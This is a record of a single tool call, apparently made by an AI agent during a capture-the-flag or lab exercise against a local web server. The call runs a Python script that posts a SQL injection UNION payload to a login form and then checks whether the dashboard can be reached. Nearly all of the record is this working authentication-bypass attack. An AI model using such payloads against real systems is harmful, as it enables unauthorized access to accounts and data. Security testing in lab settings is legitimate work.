# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse, http.cookiejar\n\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\n\ndef post(u,p):\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    r=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10)\n    return r.read().decode()\n\n# variant A: session_regen (GET /?regen=1 first)\ntry:\n    r=op.open('http://127.0.0.1:32827/?regen=1',timeout=10)\n    print('regen page:',r.read().decode()[:100])\nexcept Exception as e:\n    print('regen err',e)\nprint('login:',post(\"xxx' UNION SELECT 'zzz'-- -\",'zzz'))\nfor c in cj: print('cookie',c.name,c.value)\ntry:\n    r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n    b=r.read().decode()\n    print('dashboard',r.status,len(b),b[:200])\nexcept Exception as e:\n    print('dash err',e)\nEOF"},"identifier":"union_login_regen"}
```

